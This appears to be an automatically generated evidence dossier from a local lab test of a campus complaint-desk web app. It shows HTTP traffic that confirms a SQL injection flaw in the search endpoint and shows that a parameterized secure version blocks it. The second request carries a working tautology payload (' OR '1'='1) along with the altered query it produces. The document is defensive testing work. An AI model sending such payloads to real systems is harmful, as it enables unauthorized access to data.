# Evidence Dossier: CD-LAB-04 — SQL Injection (SQLi)

**Generated:** 2026-11-30T14:39:26.871Z  
**Target Environment:** Local Controlled Workstation (`127.0.0.1`)  
**Data Classification:** Synthetic Educational Fixtures Only (`@campus.edu`)  

---

## 1. Executive Assessment Summary

- **Vulnerability ID:** `CD-LAB-04`
- **Assessment Status:** Confirmed Genuine & Exploitable in Lab; Prevented in Secure Mode
- **Raw Traffic Log:** [`raw-traffic.json`](./raw-traffic.json)

---

## 2. HTTP Request and Response Traffic Log

### Step 1: 1. Benign search query ("Keyboard") in Lab

- **Timestamp:** `2026-11-30T14:39:26.518Z`
- **Target:** `LAB`
- **Endpoint:** `GET /lab/api/complaints/search?q=Keyboard`
- **Status Code:** `200`

#### Request Headers & Body
```http
GET /lab/api/complaints/search?q=Keyboard HTTP/1.1



```

#### Response Headers & Body
```http
HTTP/1.1 200
access-control-allow-credentials: true
access-control-allow-headers: Content-Type, Authorization, X-Requested-With
access-control-allow-methods: GET, POST, PUT, PATCH, DELETE, OPTIONS
access-control-allow-origin: http://127.0.0.1:4001
connection: keep-alive
content-length: 276
content-type: application/json; charset=utf-8
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"114-ynC0TK+vOGgxT/6LMRrt9l9Is6w"
keep-alive: timeout=5
x-powered-by: Express

{
  "success": true,
  "vulnerability": "CD-LAB-04: Unsanitized search parameter dynamically interpolated into SQL statement",
  "queryExecuted": "SELECT id, ticket_ref, subject, status FROM complaints WHERE subject = 'Keyboard' OR subject LIKE '%Keyboard%' LIMIT 5",
  "count": 0,
  "items": []
}
```

**Observation:**  
> Benign query matched 0 complaint.

---

### Step 2: 2. Injected boolean condition (SQLi probe) in Lab

- **Timestamp:** `2026-11-30T14:39:26.520Z`
- **Target:** `LAB`
- **Endpoint:** `GET /lab/api/complaints/search?q=NoSuchKeyword12345'%20OR%20'1'%3D'1`
- **Status Code:** `200`

#### Request Headers & Body
```http
GET /lab/api/complaints/search?q=NoSuchKeyword12345'%20OR%20'1'%3D'1 HTTP/1.1



```

#### Response Headers & Body
```http
HTTP/1.1 200
access-control-allow-credentials: true
access-control-allow-headers: Content-Type, Authorization, X-Requested-With
access-control-allow-methods: GET, POST, PUT, PATCH, DELETE, OPTIONS
access-control-allow-origin: http://127.0.0.1:4001
connection: keep-alive
content-length: 1023
content-type: application/json; charset=utf-8
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"3ff-xglrYzmiRDk6FoZFFNq1KRH/3gM"
keep-alive: timeout=5
x-powered-by: Express

{
  "success": true,
  "vulnerability": "CD-LAB-04: Unsanitized search parameter dynamically interpolated into SQL statement",
  "queryExecuted": "SELECT id, ticket_ref, subject, status FROM complaints WHERE subject = 'NoSuchKeyword12345' OR '1'='1' OR subject LIKE '%NoSuchKeyword12345' OR '1'='1%' LIMIT 5",
  "count": 5,
  "items": [
    {
      "id": "11111111-1111-4111-8111-000000000001",
      "ticket_ref": "LAB-2026-0001",
      "subject": "Lab A Workstation Memory Fault",
      "status": "submitted"
    },
    {
      "id": "11111111-1111-4111-8111-000000000002",
      "ticket_ref": "LAB-2026-0002",
      "subject": "Hostel WiFi Connectivity Issue",
      "status": "submitted"
    },
    {
      "id": "11111111-1111-4111-8111-000000000003",
      "ticket_ref": "LAB-2026-0003",
      "subject": "Library Study Room AC Defect",
      "status": "submitted"
    },
    {
      "id": "11111111-1111-4111-8111-000000000004",
      "ticket_ref": "LAB-2026-0004",
      "subject": "Projector Bulb Blown in Seminar Hall",
      "status": "in_progress"
    },
    {
      "id": "a7575d23-0f9f-4c6f-83b2-7b0d6597c1a5",
      "ticket_ref": "LAB-2026-4998",
      "subject": "Lab Equipment Malfunction (XSS PoC)",
      "status": "submitted"
    }
  ]
}
```

**Observation:**  
> VULNERABILITY CONFIRMED: Query logic altered via string interpolation. Non-matching prefix combined with tautology ('1'='1') forced evaluation to true for all rows, returning 5 records (capped at hard LIMIT 5). Projection verified non-sensitive: only id, ticket_ref, subject, status.

---

### Step 3: 3. Injected boolean condition against Secure Parameterized API

- **Timestamp:** `2026-11-30T14:39:26.522Z`
- **Target:** `SECURE`
- **Endpoint:** `GET /api/complaints?q=NoSuchKeyword12345'%20OR%20'1'%3D'1`
- **Status Code:** `200`

#### Request Headers & Body
```http
GET /api/complaints?q=NoSuchKeyword12345'%20OR%20'1'%3D'1 HTTP/1.1
Cookie: campusdesk_session=[REDACTED]


```

#### Response Headers & Body
```http
HTTP/1.1 200
connection: keep-alive
content-length: 195
content-security-policy: default-src 'self';base-uri 'self';font-src 'self';form-action 'self';frame-ancestors 'none';img-src 'self' data:;object-src 'none';script-src 'self';script-src-attr 'none';style-src 'self' 'unsafe-inline';upgrade-insecure-requests;connect-src 'self'
content-type: application/json; charset=utf-8
cross-origin-opener-policy: same-origin
cross-origin-resource-policy: same-origin
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"c3-snQ4WkfRoAwkXL2mHVFwgSOqfyM"
keep-alive: timeout=5
origin-agent-cluster: ?1
referrer-policy: strict-origin-when-cross-origin
vary: Origin
x-content-type-options: nosniff
x-dns-prefetch-control: off
x-download-options: noopen
x-frame-options: DENY
x-permitted-cross-domain-policies: none
x-request-id: c7c328b1-a662-44f4-b6bf-a292eb760f19
x-xss-protection: 0

{
  "success": true,
  "data": {
    "items": []
  },
  "meta": {
    "requestId": "c7c328b1-a662-44f4-b6bf-a292eb760f19",
    "timestamp": "2026-11-30T14:39:26.521Z",
    "pagination": {
      "page": 1,
      "limit": 20,
      "total": 0,
      "totalPages": 0
    }
  }
}
```

**Observation:**  
> SECURE BEHAVIOR CONFIRMED: Secure API returned 0 matching complaints. Parameterized query treated quotes and operators as literal text search.

---


## 3. Comparative Security Analysis

| Evaluation Metric | Vulnerable Lab Mode (`:4001`) | Secure Production Mode (`:4000`) |
| :--- | :--- | :--- |
| **Authentication Enforcement** | Present (session cookie) | Present (session cookie + CSRF) |
| **Access Control Mechanism** | None / Defective | Strict Server-Authoritative Policy |
| **Observed Security Behavior** | Vulnerability reproduced | Secure rejection (404/403/429/Encoded) |
| **Data Integrity / Confidentiality** | Boundary violated | Integrity & Confidentiality preserved |
